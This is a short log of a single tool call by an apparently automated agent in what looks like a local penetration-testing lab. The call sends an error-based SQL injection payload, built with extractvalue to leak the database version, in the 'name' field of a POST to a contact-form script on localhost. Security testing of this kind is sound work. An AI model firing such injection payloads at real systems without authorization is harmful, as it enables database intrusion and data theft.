# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, compare with baseline 302/18555; SQL error text in body means error-based works","directly_call_identifier":"error_based_extractvalue_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"name=test' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -\u0026email=test@a.com\u0026subject=1\u0026message=1","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32858/send.php"}}
```

